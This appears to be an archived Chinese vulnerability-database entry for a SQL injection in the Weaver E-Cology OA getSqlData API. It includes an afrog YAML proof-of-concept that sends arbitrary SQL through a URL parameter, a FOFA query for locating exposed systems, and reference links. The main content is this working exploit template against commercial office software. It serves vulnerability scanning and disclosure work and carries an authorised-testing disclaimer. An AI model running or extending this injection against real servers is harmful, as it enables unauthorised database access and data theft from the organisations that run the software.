---
title: 'e-cology-getsqldata-sql-inject: 泛微OA E-Cology getSqlData SQL注入漏洞'
cve: ''
severity: 高危
type: ''
vendor: 泛微
product: 泛微OA E-Cology
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/e-cology-getsqldata-sql-inject.yaml
biupoc_url: https://poc.biu.life/ti/_UCCJSl_LLP2ppMsAu7gZM5KXJkEzGh2TolJp2DNvm85NOTl6gQt-t3dZ2Wbx2zQoscb7tBX-QxKkHlHKxpA3Jrt2ogGcL13_Y2aureP4gCjTWIcYJSVBTkMWPBWeqM
references:
- https://github.com/Threekiii/Vulnerability-Wiki/blob/master/docs-base/docs/oa/%E6%B3%9B%E5%BE%AEOA-E-Cology-getSqlData-SQL%E6%B3%A8%E5%85%A5%E6%BC%8F%E6%B4%9E.md
- https://peiqi.wgpsec.org/wiki/oa/%E6%B3%9B%E5%BE%AEOA/%E6%B3%9B%E5%BE%AEOA%20E-Cology%20getSqlData%20SQL%E6%B3%A8%E5%85%A5%E6%BC%8F%E6%B4%9E.html
- https://www.hackjie.com/docs/3338.html
- https://www.ddpoc.com/DVB-2022-3608.html
- https://github.com/emadshanab/goby-poc1/blob/goby-poc/weaver_OA_E_Cology_getSqlData_SQL_injection_vulnerability.json
- https://avd.aliyun.com/detail?id=AVD-2022-1432456
- https://www.cnblogs.com/pursue-security/p/17677247.html
- https://www.saury.net/1301.html
- https://github.com/eeeeeeeeee-code/POC/blob/main/wpoc/%E6%B3%9B%E5%BE%AEOA/%E6%B3%9B%E5%BE%AEOA-E-Cology-Getdata.jsp%E5%AD%98%E5%9C%A8SQL%E6%B3%A8%E5%85%A5%E6%BC%8F%E6%B4%9E.md
- https://stack.chaitin.com/vuldb/detail/b3d7d832-5a3f-4f41-ba5e-2deb989f234e
---

# e-cology-getsqldata-sql-inject: 泛微OA E-Cology getSqlData SQL注入漏洞

> 数据来源：[BiuPoC](https://poc.biu.life/ti/_UCCJSl_LLP2ppMsAu7gZM5KXJkEzGh2TolJp2DNvm85NOTl6gQt-t3dZ2Wbx2zQoscb7tBX-QxKkHlHKxpA3Jrt2ogGcL13_Y2aureP4gCjTWIcYJSVBTkMWPBWeqM) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：泛微OA E-Cology
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

fofa: app="泛微-协同办公OA"

## PoC

```yaml
id: e-cology-getsqldata-sql-inject

info:
  name: 泛微OA E-Cology getSqlData SQL注入漏洞
  author: zan8in
  severity: critical
  description: |-
    fofa: app="泛微-协同办公OA"
  tags: ecology,sql-inject
  created: 2023/06/23

rules:
  r0:
    request:
      method: GET
      path: /Api/portal/elementEcodeAddon/getSqlData?sql=select%20@@version
    expression: response.status == 200 && response.body.bcontains(b'{"api_status":') && response.body.bcontains(b'"status":true}')
expression: r0()
```

独立文件：[`pocs/2025/2025_e-cology-getsqldata-sql-inject-泛微oa-e-cology-getsqldata-sql注入漏洞.yaml`](../../pocs/2025/2025_e-cology-getsqldata-sql-inject-泛微oa-e-cology-getsqldata-sql注入漏洞.yaml)


## 参考链接

- 来源：https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/e-cology-getsqldata-sql-inject.yaml
- https://github.com/Threekiii/Vulnerability-Wiki/blob/master/docs-base/docs/oa/%E6%B3%9B%E5%BE%AEOA-E-Cology-getSqlData-SQL%E6%B3%A8%E5%85%A5%E6%BC%8F%E6%B4%9E.md
- https://peiqi.wgpsec.org/wiki/oa/%E6%B3%9B%E5%BE%AEOA/%E6%B3%9B%E5%BE%AEOA%20E-Cology%20getSqlData%20SQL%E6%B3%A8%E5%85%A5%E6%BC%8F%E6%B4%9E.html
- https://www.hackjie.com/docs/3338.html
- https://www.ddpoc.com/DVB-2022-3608.html
- https://github.com/emadshanab/goby-poc1/blob/goby-poc/weaver_OA_E_Cology_getSqlData_SQL_injection_vulnerability.json
- https://avd.aliyun.com/detail?id=AVD-2022-1432456
- https://www.cnblogs.com/pursue-security/p/17677247.html
- https://www.saury.net/1301.html
- https://github.com/eeeeeeeeee-code/POC/blob/main/wpoc/%E6%B3%9B%E5%BE%AEOA/%E6%B3%9B%E5%BE%AEOA-E-Cology-Getdata.jsp%E5%AD%98%E5%9C%A8SQL%E6%B3%A8%E5%85%A5%E6%BC%8F%E6%B4%9E.md
- https://stack.chaitin.com/vuldb/detail/b3d7d832-5a3f-4f41-ba5e-2deb989f234e
